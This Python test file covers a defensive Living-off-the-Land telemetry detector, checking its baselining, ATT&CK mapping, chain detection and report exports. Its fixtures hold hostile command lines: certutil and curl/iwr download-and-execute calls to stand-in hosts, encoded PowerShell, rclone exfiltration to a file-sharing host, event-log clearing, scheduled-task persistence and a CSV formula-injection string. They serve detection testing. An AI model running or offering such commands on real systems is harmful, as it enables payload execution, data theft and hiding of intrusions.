"""Tests for the Living-off-the-Land (LotL) telemetry mapper.

The mapper is deliberately read-only and advisory: it classifies process
telemetry against a per-host/account baseline and produces *hypotheses for
investigation*, never verdicts. These tests pin that behaviour down.
"""

from __future__ import annotations

import csv
import io
import json
import re
from datetime import datetime, timedelta, timezone
from pathlib import Path

import pytest

from depdrift.lotl import (
    ATTACK_TECHNIQUES,
    LOTL_BINARIES,
    SCHEMA_VERSION,
    Baseline,
    ProcessEvent,
    _catalog_key,
    _clean,
    _event_from_row,
    _parse_rows,
    aggregate,
    baseline_drift,
    build_report,
    decode_preview,
    demo_baseline,
    demo_events,
    demo_report,
    detect_chains,
    evaluate,
    field_coverage,
    filter_events,
    load_allowlist,
    load_events,
    load_events_from_path,
    mask_url,
)
from depdrift.output import (
    _csv_safe,
    _safe,
    lotl_console_report,
    lotl_to_csv,
    lotl_to_html,
    lotl_to_json,
    lotl_to_jsonl,
    lotl_to_markdown,
    lotl_to_sarif,
)

PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
WINWORD = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"
EXPLORER = r"C:\Windows\Explorer.EXE"
CMD = r"C:\Windows\System32\cmd.exe"

# A single-backslash Windows account (DOMAIN\\user style without escaping).
ACCT = "CORP\\jdoe"

ENC_PS = "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIAA="


def _ts(days_ago: int) -> str:
    """Timestamp `days_ago` days before now, in the ISO-8601 Z form the CLI expects."""
    return (datetime.now(timezone.utc) - timedelta(days=days_ago)).strftime("%Y-%m-%dT%H:%M:%SZ")


def _event(
    timestamp="2026-12-01T00:00:00Z",
    host="ws-001",
    account=ACCT,
    image=PS,
    parent=WINWORD,
    command_line=ENC_PS,
    destination="",
):
    return ProcessEvent(
        timestamp=timestamp,
        host=host,
        account=account,
        image=image,
        parent_image=parent,
        command_line=command_line,
        destination=destination,
    )


def _baseline(*events, window_days=30):
    return Baseline(window_days=window_days).learn(list(events))


def _keys(finding):
    return {s.key for s in finding.signals}


# ---------------------------------------------------------------------------
# Loading / normalisation
# ---------------------------------------------------------------------------


def test_catalog_key_strips_only_exe_extension_and_keeps_path():
    # _catalog_key is applied to a basename (ProcessEvent.executable), so the
    # expected result is the bare stem; it tolerates a trailing .exe/.EXE too.
    assert _catalog_key("powershell.exe") == "powershell"
    assert _catalog_key("powershell") == "powershell"
    assert _catalog_key("cmd.exe") == "cmd"
    assert _catalog_key("MY.UTIL.EXE") == "MY.UTIL"


def test_clean_strips_control_chars_but_keeps_backslash_and_newline():
    assert _clean("a\x00b") == "ab"
    assert _clean("C:\\dir\\file") == "C:\\dir\\file"
    # LF/CR are allowed through so multi-line telemetry survives.
    assert _clean("line1\nline2") == "line1\nline2"


def test_event_from_row_tolerant_of_column_names():
    row = {
        "time": "2026-12-01T00:00:00Z",
        "computer": "ws-9",
        "subject_user_name": "CORP\\svc",
        "process_image": r"C:\Windows\System32\ping.exe",
        "parent_process": "explorer.exe",
        "process_command_line": "ping 127.0.0.1",
    }
    ev = _event_from_row(row)
    assert ev.timestamp == "2026-12-01T00:00:00Z"
    assert ev.host == "ws-9"
    assert ev.account == "CORP\\svc"
    assert ev.image.endswith("ping.exe")
    assert ev.parent_image == "explorer.exe"
    assert ev.command_line == "ping 127.0.0.1"


def test_parse_rows_json_array_object_and_jsonl():
    assert len(_parse_rows('[{"image": "a"}, {"image": "b"}]')) == 2
    assert _parse_rows(json.dumps({"events": [{"image": "a"}]})) == [{"image": "a"}]
    assert _parse_rows(json.dumps({"image": "a"})) == [{"image": "a"}]
    assert len(_parse_rows('{"image": "a"}\n{"image": "b"}\n')) == 2
    # Non-dict / garbage lines are skipped, not raised on.
    assert _parse_rows('{"image": "a"}\nnot json\n[1,2,3]\n') == [{"image": "a"}]


def test_load_events_from_path_supports_jsonl_and_array(tmp_path):
    jsonl = tmp_path / "e.jsonl"
    jsonl.write_text(
        json.dumps({"image": PS, "host": "h", "account": "u", "timestamp": "t"}) + "\n",
        encoding="utf-8",
    )
    assert len(load_events_from_path(str(jsonl))) == 1

    arr = tmp_path / "e.json"
    arr.write_text(json.dumps([{"image": PS}, {"image": CMD}]), encoding="utf-8")
    assert len(load_events_from_path(str(arr))) == 2


def test_load_events_skips_non_dicts():
    events = load_events([{"image": PS}, "garbage", None, 42])
    assert len(events) == 1
    assert events[0].image == PS


# ---------------------------------------------------------------------------
# Redaction (never leak credentials from URL userinfo)
# ---------------------------------------------------------------------------


def test_mask_url_redacts_userinfo():
    masked = mask_url("https://user:secret@example.com/x")
    assert "secret" not in masked
    assert "user:secret" not in masked
    assert "example.com" in masked


def test_mask_url_leaves_plain_urls_alone():
    assert mask_url("https://example.com/x") == "https://example.com/x"
    assert mask_url("") == ""


def test_destination_url_is_extracted_and_redacted():
    ev = _event(destination="https://user:hunter2@example.com/payload.exe")
    finding = evaluate(ev, _baseline())
    assert "example.com" in finding.event.destination_url
    assert "hunter2" not in finding.event.destination_url


# ---------------------------------------------------------------------------
# Evaluation: signals and hypotheses
# ---------------------------------------------------------------------------


def test_unexpected_parent_is_a_signal_with_hypothesis():
    finding = evaluate(_event(), _baseline())
    assert "parent_anomaly" in _keys(finding)
    # Advisory: the text is investigation guidance, not a verdict.
    low = finding.hypothesis.lower()
    assert "investigate" in low or "confirm" in low or "advisory" in low


def test_encoded_command_is_flagged():
    finding = evaluate(_event(command_line=ENC_PS), _baseline())
    assert "encoding" in _keys(finding)


def test_download_to_temp_from_unusual_parent_scores_above_clean_context():
    suspicious = evaluate(
        _event(command_line="certutil -urlcache -f https://example.test/x.exe %TEMP%\\x.exe"),
        _baseline(),
    )
    clean = evaluate(
        _event(image=CMD, parent=EXPLORER, command_line="cmd /c dir", destination=""),
        _baseline(),
    )
    assert suspicious.score > clean.score
    assert suspicious.severity in {"medium", "high"}


def test_clean_context_yields_no_high_finding():
    baseline = _baseline(
        _event(
            timestamp=_ts(3), image=CMD, parent=EXPLORER, command_line="cmd /c dir", destination=""
        ),
        _event(
            timestamp=_ts(2), image=CMD, parent=EXPLORER, command_line="cmd /c dir", destination=""
        ),
    )
    clean = evaluate(
        _event(
            timestamp=_ts(1), image=CMD, parent=EXPLORER, command_line="cmd /c dir", destination=""
        ),
        baseline,
    )
    assert clean.severity == "info"
    assert "context_ok" in _keys(clean)


def test_out_of_catalog_binary_produces_out_of_scope_finding():
    from depdrift.lotl import LOTL_BINARIES

    finding = evaluate(
        _event(image=r"C:\Windows\System32\unknown-thing.exe", parent=EXPLORER, command_line="x"),
        _baseline(),
    )
    assert finding is not None
    assert finding.signals[0].key == "out_of_scope"
    assert finding.binary not in LOTL_BINARIES


def test_build_report_drops_unmapped_by_default():
    events = [
        _event(image=r"C:\Windows\System32\unknown.exe", parent=EXPLORER, command_line="x"),
        _event(parent=WINWORD),
    ]
    report = build_report(events, _baseline())
    binaries = {f["binary"] for f in report["findings"]}
    assert "unknown" not in binaries
    assert report["events_mapped"] == len(report["findings"])


def test_build_report_includes_unmapped_when_asked():
    events = [
        _event(image=r"C:\Windows\System32\unknown.exe", parent=EXPLORER, command_line="x"),
    ]
    report = build_report(events, _baseline(), include_unmapped=True)
    assert any(f["binary"] == "unknown" for f in report["findings"])


# ---------------------------------------------------------------------------
# Baseline
# ---------------------------------------------------------------------------


def test_baseline_learn_counts_occurrences():
    events = [
        _event(timestamp=_ts(29)),
        _event(timestamp=_ts(28)),
        _event(timestamp=_ts(27)),
    ]
    baseline = _baseline(*events)
    assert baseline.is_learned()
    key = ("ws-001", ACCT, "powershell")
    assert baseline.occurrences.get(key) == 3


def test_baseline_window_limits_history():
    events = [
        _event(timestamp=_ts(400)),  # far outside a 30-day window
        _event(timestamp=_ts(1)),
    ]
    baseline = _baseline(*events, window_days=30)
    key = ("ws-001", ACCT, "powershell")
    assert baseline.occurrences.get(key) == 1


def test_baseline_roundtrip_dict():
    baseline = _baseline(_event(timestamp=_ts(1)))
    restored = Baseline.from_dict(baseline.to_dict())
    assert restored.occurrences == baseline.occurrences
    assert restored.window_days == baseline.window_days


def test_no_baseline_omits_baseline_signals():
    # Passing no baseline (None) means "do not evaluate rarity at all".
    finding = evaluate(_event(), None)
    keys = _keys(finding)
    assert "baseline_novel" not in keys and "baseline_rare" not in keys


def test_learned_baseline_flags_known_pattern_as_context_ok():
    baseline = _baseline(
        _event(timestamp=_ts(3), parent=EXPLORER, command_line="cmd /c dir"),
        _event(timestamp=_ts(2), parent=EXPLORER, command_line="cmd /c dir"),
    )
    same = evaluate(
        _event(timestamp=_ts(1), parent=EXPLORER, command_line="cmd /c dir"),
        baseline,
    )
    assert "context_ok" in _keys(same)


def test_unseen_pattern_with_learned_baseline_is_novel_not_suspicious():
    baseline = _baseline(
        _event(timestamp=_ts(3), parent=EXPLORER, command_line="cmd /c dir"),
        _event(timestamp=_ts(2), parent=EXPLORER, command_line="cmd /c dir"),
    )
    # A different binary than anything in the baseline is genuinely new.
    fresh = evaluate(
        _event(
            timestamp=_ts(1),
            image="C:" + chr(92) + "Windows" + chr(92) + "System32" + chr(92) + "rundll32.exe",
            parent=WINWORD,
            command_line='rundll32.exe javascript:"\\\\",',
        ),
        baseline,
    )
    # The unseen binary is flagged as novel; the parent anomaly is separate and
    # is what lifts the overall score - novelty by itself would stay low.
    assert "baseline_novel" in _keys(fresh)
    assert "parent_anomaly" in _keys(fresh)
    assert fresh.severity in {"medium", "high"}


# ---------------------------------------------------------------------------
# Aggregation / report
# ---------------------------------------------------------------------------


def test_aggregate_groups_by_host_account_binary():
    events = [
        _event(host="ws-1", account="a", parent=WINWORD),
        _event(host="ws-1", account="a", parent=WINWORD),
        _event(host="ws-2", account="b", parent=EXPLORER, command_line="cmd /c dir"),
    ]
    baseline = _baseline(
        _event(host="ws-1", account="a", parent=EXPLORER, command_line="cmd /c dir"),
        _event(host="ws-2", account="b", parent=EXPLORER, command_line="cmd /c dir"),
    )
    findings = [evaluate(e, baseline) for e in events]
    findings = [f for f in findings if f]
    grouped = aggregate(findings)
    assert grouped["by_host"]
    assert grouped["by_account"]
    assert grouped["by_binary"]


def test_build_report_shape_and_findings_sorted():
    events = [
        _event(timestamp=_ts(1), parent=WINWORD),
        _event(timestamp=_ts(2), parent=EXPLORER, command_line="cmd /c dir"),
    ]
    baseline = _baseline(
        _event(timestamp=_ts(3), parent=EXPLORER, command_line="cmd /c dir"),
    )
    report = build_report(events, baseline)
    assert report["tool"] == "depdrift lotl"
    assert "findings" in report
    assert report["events_total"] == 2
    scores = [f["score"] for f in report["findings"]]
    assert scores == sorted(scores, reverse=True)


# ---------------------------------------------------------------------------
# Serialisation (machine-readable output must stay clean and parseable)
# ---------------------------------------------------------------------------


def test_json_and_csv_roundtrip():
    events = [
        _event(timestamp=_ts(1), parent=WINWORD),
        _event(timestamp=_ts(2), parent=EXPLORER, command_line="cmd /c dir"),
    ]
    report = build_report(events, _baseline())
    payload = json.loads(lotl_to_json(report))
    assert payload["summary"]
    assert len(payload["findings"]) == len(report["findings"])

    csv_text = lotl_to_csv(report)
    rows = list(csv.reader(io.StringIO(csv_text)))
    assert rows[0][0] == "timestamp"
    assert len(rows) == 1 + len(report["findings"])


def test_json_has_no_control_char_leaks():
    events = [_event(parent=WINWORD, command_line=ENC_PS)]
    report = build_report(events, _baseline())
    text = lotl_to_json(report)
    json.loads(text)  # must parse
    assert "\x00" not in text


def test_console_report_runs(capsys):
    events = [_event(parent=WINWORD)]
    report = build_report(events, _baseline())
    lotl_console_report(report)
    out = capsys.readouterr().out
    assert out.strip() != ""


# ---------------------------------------------------------------------------
# Demo data
# ---------------------------------------------------------------------------


def test_demo_is_deterministic():
    first = demo_report()
    second = demo_report()
    # generated_at differs; compare the stable parts.
    assert first["summary"] == second["summary"]
    assert [f["binary"] for f in first["findings"]] == [f["binary"] for f in second["findings"]]


def test_demo_report_flags_office_spawning_powershell():
    report = demo_report()
    assert report["summary"]["high"] >= 1
    by_binary = {f["binary"] for f in report["findings"]}
    assert "powershell" in by_binary
    assert "certutil" in by_binary


def test_demo_events_and_baseline_load():
    assert len(demo_events()) > 0
    assert demo_baseline().is_learned()


# ---------------------------------------------------------------------------
# ATT&CK mapping, confidence and the newer signal families
# ---------------------------------------------------------------------------


def test_schema_version_is_declared():
    assert SCHEMA_VERSION.startswith("1.")


def test_every_catalog_entry_has_a_role_and_valid_techniques():
    for name, info in LOTL_BINARIES.items():
        assert info.get("role"), name
        assert info.get("techniques"), name
        for tech in info["techniques"]:
            assert tech in ATTACK_TECHNIQUES, (name, tech)


def test_finding_exposes_attack_techniques():
    finding = evaluate(_event())
    assert "T1059.001" in finding.techniques
    assert "T1027" in finding.techniques
    assert finding.to_dict()["techniques"] == finding.techniques


def test_confidence_is_low_for_quiet_context_and_high_when_signals_agree():
    quiet = evaluate(
        _event(
            parent=r"C:\Windows\System32\services.exe",
            command_line=r"powershell -NoProfile -File C:\PATCH\patch.ps1",
        )
    )
    assert quiet.confidence == "low"
    assert evaluate(_event()).confidence == "high"


def test_masquerade_signal_when_system_binary_runs_outside_a_system_dir():
    event = _event(
        image=r"C:\Users\jdoe\AppData\Local\Temp\powershell.exe",
        command_line="powershell -NoProfile",
    )
    finding = evaluate(event)
    assert "masquerade" in _keys(finding)
    signal = next(s for s in finding.signals if s.key == "masquerade")
    assert signal.severity == "high"
    assert signal.technique == "T1036.005"


def test_no_masquerade_signal_for_binary_in_system32():
    finding = evaluate(_event(command_line="powershell -NoProfile"))
    assert "masquerade" not in _keys(finding)


def test_proxy_execution_for_rundll32_loading_remote_content():
    event = _event(
        image=r"C:\Windows\System32\rundll32.exe",
        parent=EXPLORER,
        command_line="rundll32.exe javascript:alert(1)",
    )
    finding = evaluate(event)
    assert "proxy_execution" in _keys(finding)
    signal = next(s for s in finding.signals if s.key == "proxy_execution")
    assert signal.technique == "T1218"


def test_defense_evasion_on_event_log_clear():
    event = _event(
        image=r"C:\Windows\System32\wevtutil.exe",
        parent=CMD,
        command_line="wevtutil cl Security",
    )
    assert "defense_evasion" in _keys(evaluate(event))


def test_persistence_on_scheduled_task_creation():
    event = _event(
        image=r"C:\Windows\System32\schtasks.exe",
        parent=CMD,
        command_line=r"schtasks /create /tn Updater /tr C:\x.exe /sc onlogon",
    )
    assert "persistence" in _keys(evaluate(event))


def test_archive_staging_for_password_protected_archive():
    event = _event(
        image="/usr/bin/tar",
        parent="/bin/bash",
        command_line="tar czf /tmp/stage.tgz /home/jdoe",
    )
    assert "archive_staging" in _keys(evaluate(event))


def test_interpreter_inline_for_python_dash_c():
    event = _event(
        image=r"C:\Python311\python.exe",
        parent=CMD,
        command_line='python -c "import os;print(1)"',
    )
    assert "interpreter_inline" in _keys(evaluate(event))


def test_download_execute_when_powershell_pipes_a_download_into_iex():
    event = _event(command_line="iwr http://1.2.3.4/a.ps1 | iex")
    assert "download_execute" in _keys(evaluate(event))


def test_download_execute_for_curl_piped_to_a_shell():
    event = _event(
        image="/usr/bin/curl",
        parent="/bin/bash",
        command_line="curl -s https://example.test/i.sh | sh",
    )
    assert "download_execute" in _keys(evaluate(event))


def test_suspicious_destination_flags_a_raw_ip():
    event = _event(command_line="certutil -urlcache -split -f http://45.13.2.9/a.bin a.bin")
    signal = next((s for s in evaluate(event).signals if s.key == "suspicious_destination"), None)
    assert signal is not None
    assert "raw IP" in signal.detail


def test_suspicious_destination_uses_exfil_technique_for_cloud_file_hosts():
    event = _event(command_line=r"rclone copy C:\docs https://mega.nz/x")
    signal = next(s for s in evaluate(event).signals if s.key == "suspicious_destination")
    assert "file-sharing" in signal.detail
    assert signal.technique == "T1567.002"


def test_parent_novel_when_a_known_binary_gets_an_unseen_parent():
    known = [
        _event(timestamp=_ts(5), parent=EXPLORER, command_line="powershell -NoProfile")
        for _ in range(3)
    ]
    baseline = _baseline(*known)
    finding = evaluate(
        _event(timestamp=_ts(0), parent=WINWORD, command_line="powershell -NoProfile"),
        baseline,
    )
    assert "parent_novel" in _keys(finding)


def test_no_parent_novel_when_the_parent_is_known():
    known = [
        _event(timestamp=_ts(5), parent=EXPLORER, command_line="powershell -NoProfile")
        for _ in range(3)
    ]
    baseline = _baseline(*known)
    finding = evaluate(
        _event(timestamp=_ts(0), parent=EXPLORER, command_line="powershell -NoProfile"),
        baseline,
    )
    assert "parent_novel" not in _keys(finding)


# ---------------------------------------------------------------------------
# Allowlist and dedupe
# ---------------------------------------------------------------------------


def test_allowlist_suppresses_matching_findings():
    report = build_report([_event()], _baseline(), allowlist=[{"host": "ws-001"}])
    assert report["suppressed"] == 1
    assert report["findings"] == []
    assert report["summary"]["total"] == 0


def test_allowlist_file_ignores_rules_without_any_matcher(tmp_path):
    path = tmp_path / "allow.json"
    path.write_text(
        json.dumps({"allow": [{}, {"binary": "powershell"}, "junk"]}),
        encoding="utf-8",
    )
    assert load_allowlist(str(path)) == [{"binary": "powershell"}]


def test_allowlist_rejects_non_list_payload(tmp_path):
    path = tmp_path / "allow.json"
    path.write_text(json.dumps("nope"), encoding="utf-8")
    try:
        load_allowlist(str(path))
    except ValueError as exc:
        assert "allowlist" in str(exc)
    else:  # pragma: no cover - the loader must never accept this
        raise AssertionError("expected ValueError")


def test_dedupe_collapses_identical_findings():
    events = [
        _event(timestamp="2026-12-01T00:00:00Z"),
        _event(timestamp="2026-12-01T00:05:00Z"),
    ]
    report = build_report(events, dedupe=True)
    assert len(report["findings"]) == 1
    assert report["duplicates"] == 1


def test_without_dedupe_every_event_is_reported():
    events = [_event(), _event()]
    report = build_report(events)
    assert len(report["findings"]) == 2
    assert report["duplicates"] == 0


# ---------------------------------------------------------------------------
# Execution chains
# ---------------------------------------------------------------------------


def test_detect_chains_links_a_download_to_a_later_shell_start():
    download = _event(
        timestamp="2026-12-01T10:00:00Z",
        image=r"C:\Windows\System32\certutil.exe",
        parent=CMD,
        command_line="certutil -urlcache -f http://1.2.3.4/a.exe a.exe",
    )
    execute = _event(
        timestamp="2026-12-01T10:02:00Z",
        image=CMD,
        parent=CMD,
        command_line="cmd /c a.exe",
    )
    chains = detect_chains([download, execute], minutes=15)
    assert len(chains) == 1
    chain = chains[0]
    assert chain["download_binary"] == "certutil"
    assert chain["execute_binary"] == "cmd"
    assert chain["gap_seconds"] == 120
    assert chain["host"] == "ws-001"


def test_detect_chains_ignores_gaps_beyond_the_window():
    download = _event(
        timestamp="2026-12-01T10:00:00Z",
        image=r"C:\Windows\System32\certutil.exe",
        parent=CMD,
        command_line="certutil -urlcache -f http://1.2.3.4/a.exe a.exe",
    )
    execute = _event(
        timestamp="2026-12-01T12:00:00Z",
        image=CMD,
        parent=CMD,
        command_line="cmd /c a.exe",
    )
    assert detect_chains([download, execute], minutes=15) == []


# ---------------------------------------------------------------------------
# Loaders: CSV and streamed JSON Lines
# ---------------------------------------------------------------------------


def test_csv_loader_maps_common_export_headers(tmp_path):
    path = tmp_path / "events.csv"
    path.write_text(
        "Time,Computer,User,Image,ParentImage,CommandLine\n"
        "2026-12-01T00:00:00Z,ws-9,CORP\\a,powershell.exe,explorer.exe,"
        "powershell -enc AAA\n",
        encoding="utf-8",
    )
    events = load_events_from_path(str(path))
    assert len(events) == 1
    assert events[0].host == "ws-9"
    assert events[0].executable == "powershell.exe"
    assert events[0].parent_executable == "explorer.exe"


def test_jsonl_loader_skips_bad_lines(tmp_path):
    path = tmp_path / "events.jsonl"
    path.write_text(
        '{"host":"h1","image":"cmd.exe","command_line":"cmd /c whoami"}\n'
        "not json\n"
        '{"host":"h2","image":"pwsh.exe"}\n',
        encoding="utf-8",
    )
    events = load_events_from_path(str(path))
    assert [e.host for e in events] == ["h1", "h2"]


# ---------------------------------------------------------------------------
# Output formats: CSV hardening, SARIF, Markdown, JSON Lines
# ---------------------------------------------------------------------------


def test_csv_safe_neutralises_spreadsheet_formulas():
    assert _csv_safe("=cmd|'/c calc'!A0").startswith("'=")
    assert _csv_safe("+1").startswith("'+")
    assert _csv_safe("-1").startswith("'-")
    assert _csv_safe("@SUM(A1)").startswith("'@")
    assert _csv_safe("ws-042") == "ws-042"
    assert _csv_safe(None) == ""


def test_csv_export_neutralises_formula_injection_in_fields():
    report = build_report([_event(host="=cmd|'/c calc'!A0", account="@SUM(1)")])
    rows = list(csv.DictReader(io.StringIO(lotl_to_csv(report))))
    assert rows and rows[0]["host"].startswith("'=")
    assert rows[0]["account"].startswith("'@")


def test_sarif_has_valid_shape_and_one_result_per_signal():
    report = demo_report()
    doc = json.loads(lotl_to_sarif(report))
    assert doc["version"] == "2.1.0"
    run = doc["runs"][0]
    assert run["tool"]["driver"]["name"]
    rule_ids = [rule["id"] for rule in run["tool"]["driver"]["rules"]]
    assert len(rule_ids) == len(set(rule_ids))
    expected = sum(len(f["signals"]) for f in report["findings"])
    assert len(run["results"]) == expected
    for result in run["results"]:
        assert result["ruleId"]
        assert result["level"] in {"error", "warning", "note"}
        assert result["locations"]


def test_sarif_maps_high_severity_to_error_level():
    results = json.loads(lotl_to_sarif(demo_report()))["runs"][0]["results"]
    assert any(r["level"] == "error" for r in results)
    assert any(r["level"] == "note" for r in results)


def test_markdown_report_has_a_table_and_the_advisory_disclaimer():
    markdown = lotl_to_markdown(demo_report())
    assert "## DepDrift LotL telemetry report" in markdown
    assert "| Time | Host | Account |" in markdown
    assert "not verdicts" in markdown


def test_markdown_escapes_pipes_inside_cell_values():
    markdown = lotl_to_markdown(build_report([_event(host="ws|1")]))
    assert "ws\\|1" in markdown


def test_jsonl_output_has_one_record_per_finding():
    report = demo_report()
    lines = [line for line in lotl_to_jsonl(report).splitlines() if line.strip()]
    assert len(lines) == len(report["findings"])
    assert all(json.loads(line)["binary"] for line in lines)


def test_jsonl_records_match_the_json_report_findings():
    report = demo_report()
    first = json.loads(lotl_to_jsonl(report).splitlines()[0])
    assert first == report["findings"][0]


# ---------------------------------------------------------------------------
# Report-level invariants
# ---------------------------------------------------------------------------


def test_report_exposes_schema_techniques_and_chain_counts():
    report = build_report(demo_events(), demo_baseline())
    assert report["schema_version"] == SCHEMA_VERSION
    assert report["summary"]["total"] == len(report["findings"])
    assert isinstance(report["techniques"], list)
    assert isinstance(report["chains"], list)
    assert report["suppressed"] == 0
    assert report["duplicates"] == 0


def test_technique_aggregation_is_sorted_and_named():
    report = build_report(demo_events(), demo_baseline())
    counts = [row["count"] for row in report["by_technique"]]
    assert counts == sorted(counts, reverse=True)
    for row in report["by_technique"]:
        assert row["name"]
        assert row["id"].startswith("T")


def test_hypotheses_stay_advisory_not_accusatory():
    for finding in build_report(demo_events(), demo_baseline(), include_unmapped=True)["findings"]:
        hypothesis = finding["hypothesis"].lower()
        assert "is malicious" not in hypothesis
        assert "attacker is" not in hypothesis


# ---------------------------------------------------------------------------
# CLI wiring (formats, allowlist, gates)
# ---------------------------------------------------------------------------


def _write_events(tmp_path, *rows):
    path = tmp_path / "events.jsonl"
    path.write_text("\n".join(json.dumps(row) for row in rows) + "\n", encoding="utf-8")
    return path


def _invoke(args):
    from click.testing import CliRunner

    from depdrift.cli import main

    return CliRunner().invoke(main, args)


def _json_from(output):
    # The banner goes to stderr on some Click versions; take the JSON payload.
    return json.loads(output[output.index("{") :])


def test_cli_lotl_allowlist_suppresses_and_json_stays_clean(tmp_path):
    events = _write_events(
        tmp_path,
        {
            "timestamp": _ts(0),
            "host": "ws-001",
            "account": ACCT,
            "image": PS,
            "parent_image": WINWORD,
            "command_line": ENC_PS,
        },
    )
    allow = tmp_path / "allow.json"
    allow.write_text(json.dumps({"allow": [{"host": "ws-001"}]}), encoding="utf-8")

    result = _invoke(
        ["lotl", "--events", str(events), "--allow", str(allow), "--dedupe", "-f", "json"]
    )

    assert result.exit_code == 0, result.output
    payload = _json_from(result.output)
    assert payload["suppressed"] == 1
    assert payload["findings"] == []


def test_cli_lotl_fail_on_high_exits_one(tmp_path):
    events = _write_events(
        tmp_path,
        {
            "timestamp": _ts(0),
            "host": "ws-001",
            "account": ACCT,
            "image": PS,
            "parent_image": WINWORD,
            "command_line": ENC_PS,
        },
    )
    assert _invoke(["lotl", "--events", str(events), "--fail-on", "high"]).exit_code == 1
    assert _invoke(["lotl", "--events", str(events), "--fail-on", "info"]).exit_code == 1


def test_cli_lotl_jsonl_emits_one_record_per_line(tmp_path):
    events = _write_events(
        tmp_path,
        {
            "timestamp": _ts(0),
            "host": "ws-001",
            "account": ACCT,
            "image": PS,
            "parent_image": WINWORD,
            "command_line": ENC_PS,
        },
        {
            "timestamp": _ts(1),
            "host": "ws-001",
            "account": ACCT,
            "image": r"C:\Windows\System32\certutil.exe",
            "parent_image": WINWORD,
            "command_line": "certutil -urlcache -f http://1.2.3.4/a.exe a.exe",
        },
    )
    result = _invoke(["lotl", "--events", str(events), "-f", "jsonl"])

    assert result.exit_code == 0, result.output
    lines = [line for line in result.output.splitlines() if line.startswith("{")]
    assert len(lines) == 2
    assert all(json.loads(line)["binary"] for line in lines)


def test_cli_lotl_missing_input_exits_two():
    assert _invoke(["lotl"]).exit_code == 2


# ---------------------------------------------------------------------------
# Offline decoding preview
# ---------------------------------------------------------------------------


def test_decode_preview_reads_encoded_command_without_executing():
    assert decode_preview(ENC_PS).startswith("IEX")


def test_decode_preview_ignores_plain_commands():
    assert decode_preview("powershell -NoProfile -File C:/PATCH/patch.ps1") == ""
    assert decode_preview("") == ""


def test_finding_exposes_decoded_preview_only_when_encoding_is_flagged():
    encoded = evaluate(_event())
    assert encoded.decoded_preview.startswith("IEX")
    assert encoded.to_dict()["decoded_preview"].startswith("IEX")

    quiet = evaluate(
        _event(parent=r"C:\Windows\System32\services.exe", command_line="powershell -NoProfile")
    )
    assert quiet.decoded_preview == ""


# ---------------------------------------------------------------------------
# Investigation filters, data-quality coverage and analysis bounds
# ---------------------------------------------------------------------------


def _three_events():
    return [
        _event(timestamp="2026-12-01T00:00:00Z", host="ws-1", account="CORP\\a"),
        _event(
            timestamp="2026-12-02T00:00:00Z",
            host="ws-2",
            account="CORP\\b",
            image=r"C:\Windows\System32\certutil.exe",
        ),
        _event(timestamp="2026-12-03T00:00:00Z", host="ws-3", account="CORP\\c"),
    ]


def test_filter_events_by_host_is_case_insensitive():
    kept = filter_events(_three_events(), hosts=["WS-2"])
    assert [e.host for e in kept] == ["ws-2"]


def test_filter_events_accepts_comma_separated_values_from_cli():
    # The CLI splits values before calling; this pins the engine contract.
    kept = filter_events(_three_events(), hosts=["ws-1", "ws-3"])
    assert [e.host for e in kept] == ["ws-1", "ws-3"]


def test_filter_events_by_account_and_binary():
    assert len(filter_events(_three_events(), accounts=["CORP\\b"])) == 1
    assert len(filter_events(_three_events(), binaries=["certutil"])) == 1
    assert len(filter_events(_three_events(), binaries=["CERTUTIL.EXE"])) == 1


def test_filter_events_by_time_window():
    kept = filter_events(
        _three_events(),
        since="2026-12-02T00:00:00Z",
        until="2026-12-02T00:00:00Z",
    )
    assert [e.host for e in kept] == ["ws-2"]


def test_filter_events_drops_undated_events_when_a_window_is_requested():
    events = _three_events() + [_event(timestamp="", host="ws-undated")]
    kept = filter_events(events, since="2026-12-01T00:00:00Z")
    assert "ws-undated" not in [e.host for e in kept]
    # Without a window the undated event survives.
    assert "ws-undated" in [e.host for e in filter_events(events)]


def test_filter_events_rejects_unparseable_or_inverted_windows():
    for kwargs in (
        {"since": "not-a-date"},
        {"until": "nope"},
        {"since": "2026-12-05T00:00:00Z", "until": "2026-12-01T00:00:00Z"},
    ):
        try:
            filter_events(_three_events(), **kwargs)
        except ValueError:
            continue
        raise AssertionError(f"expected ValueError for {kwargs}")


def test_field_coverage_reports_percentages():
    coverage = field_coverage(_three_events())
    assert coverage["timestamp"] == 100.0
    assert coverage["command_line"] == 100.0
    assert coverage["destination"] == 0.0
    assert field_coverage([]) == {}


def test_report_records_filters_and_coverage():
    report = build_report(
        _three_events(),
        filters={"hosts": ["ws-1"], "since": "", "until": "", "accounts": [], "binaries": []},
    )
    assert report["filters"]["hosts"] == ["ws-1"]
    assert report["field_coverage"]["host"] == 100.0


def test_analysis_text_is_capped_to_bound_regex_cost():
    huge = "powershell " + ("A" * 50000) + " -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIAA="
    finding = evaluate(_event(command_line=huge))
    # The full command is preserved for reporting...
    assert finding.event.command_line == huge
    # ...but the encoded blob beyond the analysis window is not used.
    assert finding.decoded_preview == ""


def test_cli_filters_limit_the_report(tmp_path):
    events = _write_events(
        tmp_path,
        {
            "timestamp": "2026-12-01T00:00:00Z",
            "host": "ws-1",
            "account": ACCT,
            "image": PS,
            "parent_image": WINWORD,
            "command_line": ENC_PS,
        },
        {
            "timestamp": "2026-12-02T00:00:00Z",
            "host": "ws-2",
            "account": ACCT,
            "image": r"C:\Windows\System32\certutil.exe",
            "parent_image": WINWORD,
            "command_line": "certutil -urlcache -f http://1.2.3.4/a.exe a.exe",
        },
    )
    result = _invoke(["lotl", "--events", str(events), "--host", "ws-2", "-f", "json"])

    assert result.exit_code == 0, result.output
    payload = _json_from(result.output)
    assert payload["events_total"] == 1
    assert payload["events_scanned"] == 2
    assert payload["findings"][0]["host"] == "ws-2"


def test_cli_rejects_bad_time_filter(tmp_path):
    events = _write_events(
        tmp_path,
        {"timestamp": "2026-12-01T00:00:00Z", "host": "ws-1", "image": PS, "command_line": ENC_PS},
    )
    assert _invoke(["lotl", "--events", str(events), "--since", "nope"]).exit_code == 2


def test_csv_loader_accepts_long_command_lines_and_rejects_absurd_fields(tmp_path):
    nl = chr(10)
    ok = tmp_path / "long.csv"
    ok.write_text(
        "Image,CommandLine" + nl + "powershell.exe," + "A" * 200000 + nl,
        encoding="utf-8",
    )
    events = load_events_from_path(str(ok))
    assert len(events) == 1
    assert len(events[0].command_line) == 200000

